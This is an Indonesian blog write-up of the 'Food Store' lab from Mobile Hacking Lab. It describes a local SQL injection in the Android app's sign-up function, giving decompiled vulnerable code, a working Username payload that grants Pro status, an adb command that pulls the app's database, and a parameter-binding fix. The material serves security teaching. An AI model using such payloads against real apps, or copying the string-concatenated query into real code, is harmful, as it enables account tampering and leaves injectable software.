---
title: 'Mobile Hacking Lab – Food Store: Local SQL Injection'
date: '2025-10-13T22:49:37+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /mobile-hacking-lab-food-store-local-sql-injection/
author: Danang Avan Maulana
categories:
- Mobile Pentest
tags:
- Android Pentest
- Mobile Pentest
- OWASP Top 10
- SQL Injection
description: 'Write-up lab Mobile Hacking Lab Food Store: SQL injection di fungsi addUser pada SQLite lokal untuk mengubah akun menjadi Pro, lengkap dengan payload, verifikasi database, dan perbaikannya.'
wp_id: 5097
cover:
  image: Blue-And-White-Modern-Website-Development-Service-Facebook-Ad.png
  alt: 'Mobile Hacking Lab – Food Store: Local SQL Injection'
  relative: true
authors:
- dalpan
---

[Lab *Food Store*](https://www.mobilehackinglab.com/course/lab-food-store) mengandung kerentanan SQL Injection pada fungsi pendaftaran (`addUser`) yang menulis ke SQLite lokal. Aplikasi menyusun query `INSERT` dengan *string concatenation* tanpa *parameter binding*, sehingga kita bisa menyisipkan nilai `isPro = 1` lewat field `username`. Pada writeup ini saya jelaskan analisis teknis, payload yang berhasil, langkah reproducible, metode verifikasi menggunakan `adb exec-out` + SQLite Viewer, dan bukti hasil eksploitasi.

**Analisis ringkas kode (hasil decompile) :**

```
// potongan relevan dari DBHelper.addUser (decompiled)
byte[] bytes = user.getPassword().getBytes(Charsets.UTF_8);
String encodedPassword = Base64.encodeToString(bytes, 0);
String Username = user.getUsername();
byte[] bytes2 = user.getAddress().getBytes(Charsets.UTF_8);
String encodedAddress = Base64.encodeToString(bytes2, 0);
String sql = "INSERT INTO users (username, password, address, isPro) VALUES ('" + Username
    + "', '" + encodedPassword + "', '" + encodedAddress + "', 0)";
db.execSQL(sql);
```

![](Screenshot-2025-10-14-114641-1.png)

Masalah utama: `Username` dimasukkan tanpa *parameter binding* -&gt; sumber klasik SQLi.

**Proof-of-Concept (PoC)**

Payload yang berhasil (tempel ke field *Username*):

```
van', 'cGFzczEyMw==', 'YWJj', 1); /*
```

![](Screenshot-2025-10-14-110606.png)

- **van** — username yang akan dibuat
- **cGFzczEyMw==** — Base64 dari *pass123* (password untuk login)
- **YWJj** — Base64 dari *abc* (address dummy)
- **1** — set `isPro = 1`
- `); /*` — menutup `VALUES(...)` lalu membuka blok komentar, sehingga sisa query yang ditambahkan DBHelper ikut menjadi komentar. SQLite menerima komentar `/*` yang tidak ditutup sampai akhir query.

**Langkah reproduksi**

1. Install APK Food Store.
2. Buka Sign Up, paste payload di atas ke **Username**. Isi *Password* dan *Address* sembarang untuk lolos validasi.
3. Tekan Sign Up → seharusnya muncul “User Registered Successfully”.
4. Login dengan `van` / `pass123` → aplikasi menampilkan *Pro User* (contoh: Credits: 10000).

![](Screenshot-2025-10-14-110835.png)

**Verifikasi sisi database**

Langkah yang saya gunakan untuk membuktikan isi database (tanpa scripting tambahan). Perintah `run-as` hanya bisa dipakai jika aplikasinya *debuggable*; jika tidak, gunakan perangkat atau emulator yang sudah di-root:

1. Tarik file DB dari device (jalankan di PC):

```
adb exec-out run-as com.mobilehackinglab.foodstore cat /data/data/com.mobilehackinglab.foodstore/databases/userdatabase.db > userdatabase.db
```

2. Buka <https://sqliteviewer.app/> → upload `userdatabase.db`.
3. Periksa tabel `users` → kamu akan melihat record seperti:

   ```
   id | username | password      | address | isPro
   4  | van      | cGFzczEyMw==  | YWJj    | 1
   ```

   ![](Screenshot-2025-10-14-111803.png)
4. Decode Base64 untuk password: `cGFzczEyMw==` → *pass123*.

**Perbaikan**

Gunakan *parameter binding*, misalnya `ContentValues` dengan `db.insert()` atau `execSQL(sql, bindArgs)`:

```
ContentValues values = new ContentValues();
values.put("username", user.getUsername());
values.put("password", encodedPassword);
values.put("address", encodedAddress);
values.put("isPro", 0);
db.insert("users", null, values);
```

Selain itu, status premium seperti `isPro` sebaiknya divalidasi di server, bukan hanya disimpan di database lokal yang bisa diubah pengguna. Password juga sebaiknya di-hash, bukan sekadar di-encode Base64.

**Kesimpulan**

Kasus *Food Store* menegaskan bahwa pola coding sederhana (string concatenation → `execSQL`) bisa berujung pada eskalasi hak akses lokal. Perbaikannya mudah di level kode, tapi konsekuensi bisnisnya besar jika terjadi di produk nyata.

**Artifacts & commands**

- Payload (Username): `van', 'cGFzczEyMw==', 'YWJj', 1); /*`
- Pull DB: `adb exec-out run-as com.mobilehackinglab.foodstore cat /data/data/com.mobilehackinglab.foodstore/databases/userdatabase.db > userdatabase.db`
